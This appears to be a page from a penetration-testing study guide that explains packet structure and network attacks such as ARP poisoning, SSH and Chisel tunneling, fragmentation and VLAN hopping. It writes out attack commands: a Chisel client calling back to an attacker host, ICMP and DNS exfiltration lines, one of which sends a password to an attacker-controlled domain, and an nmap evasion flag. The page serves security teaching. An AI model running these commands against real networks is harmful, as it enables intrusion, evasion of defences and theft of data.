# PROTOCOLS

#### Anatomy of a packet:

To understand how to bypass systems, you have to see what the information looks like in real time. Say we try to send a password to a server. At the application layer we find the clean content: your password, for example the word "secret123". At the transport layer the packet gets a TCP header. Here it's recorded that the source port on our computer is 54321 and the destination port is 443 on the remote server.

At the network layer the IP header is added. Here our computer's internal address is specified, the server's external address, and a field called TTL, which counts down at every hop to keep the packet from getting stuck in the network forever. After that the MAC frame is added. It's important to understand that the destination MAC address here is not the server on the internet, but only our home router, because the MAC changes at every physical hop along the way.

![](../../assets/f1d6f5f723f1.png)

#### Network attacks and protocol exploitation:

**ARP Poisoning**

ARP poisoning is the classic example of an attack inside the LAN, because switches and routers simply believe what they're told. In this attack, the attacker's computer floods the network with fake broadcast messages that tell the victim's computer "I am the router", and in the same breath tell the router "I am the victim's computer". Once their tables are updated with this lie, all the traffic between them starts flowing through the attacker, who eavesdrops on everything.

**Tunneling**

Tunneling is the encapsulation (wrapping) of one protocol inside another. Because the FW usually looks only at the address and the port, if we slip, for example, website communication (HTTP) inside encrypted, legitimate server-management traffic (like SSH), it won't notice anything wrong.

SSH-based tunneling (SSH Port Forwarding):
The SSH protocol lets us create secure tunnels in a variety of configurations in order to get around network restrictions.

The Local Port Forwarding technique lets you break inward. We use a server we've already gained access to as a bridge into internal, hidden servers.

Our computer opens port 8080 locally. When we browse in Google, say, to this local address, the traffic is pulled into the encrypted tunnel, exits at the jump.ip server, and lands on the internal server on port 80.

The Remote Port Forwarding technique allows a remote tunnel, meant for the situation where we have access to a compromised server, but its FW blocks inbound connections from outside and only allows outbound ones.

The compromised server connects *outward* to our attacker computer, and asks to open port `2222` on our side. Once we connect on our computer to this port, the connection "slides" back through the tunnel and into the compromised server (Reverse Shell).

The Dynamic Port Forwarding technique serves as a universal proxy, with no specific destination in advance.

What it means: a SOCKS Proxy server is set up on our side. Any tool like [Burp](../../core-skills/tools/burp-suite.md) or [Nmap](../../core-skills/tools/nmap.md) that we point at this port will pass its commands through the tunnel, and that way we can move around freely in the corporate network.

Tunneling Tools

Sometimes the SSH service isn't available or is blocked, and that's where other "tactical" tools come in.

SOCAT works as a small software router at the port level.

What it means: the tool listens for connections on the first port (8080), and every bit that enters it is immediately copied to the destination port we defined (80), which allows connecting servers without an encrypted tunnel, but with a routing bypass.

CHISEL is a tool that wraps all the traffic inside a web communication protocol (HTTP/WebSocket).

Attacker command:

`chisel server -p 8000 --reverse`

Compromised-machine command:

`chisel client attacker.ip:8000 R:1080:socks`

What it means: advanced defense mechanisms that inspect traffic will see only normal, valid browsing to a website on port 8000, and won't realize there's an open SOCKS channel inside.

Creative ways to get around defense mechanisms. Packet fragmentation is meant to exploit the fact that older security systems inspect each packet separately. Practical command: nmap -f 10.0.0.1. What it means in practice: the packet's header is cut into tiny fragments. The firewall looks at a single fragment, doesn't recognize an attack tool's signature in it, and passes it on. Only when everything arrives at the destination server does its operating system reassemble the fragments, and the attack takes place.

The double-tagging VLAN hop exploits the blind trust of networking equipment. The practical process: we build a packet with a simple outer tag and an inner tag that belongs to a secured, isolated network. The first switch reads the outer tag, strips it and passes the packet on. The next switch sees only our fake inner tag, and puts our packet directly into the closed network.

Getting information and data out under the radar. Defense teams keep watch on file transfers and heavy traffic leaving the network. To get data out, we need to ride on transparent protocols. Ping smuggling relies on the fact that an organization's network checkers need an open protocol. Practical command: ping -c 1 -p 68656c6c6f 8.8.8.8. What it means in practice: instead of the ping sending empty random content, we injected the word "hello" converted to hexadecimal. Our server on the internet captures the pings and stitches the words into a file. DNS smuggling is the quietest, because the organization's own server does the work for us. Practical command: nslookup secret-password.attacker-domain.com. What it means in practice: we send a request to resolve a site address that contains the stolen password. The organization's server passes the query on to the private DNS server we built on the internet, and so we receive the information along with the request, without any direct connection being created between us and the compromised computer.
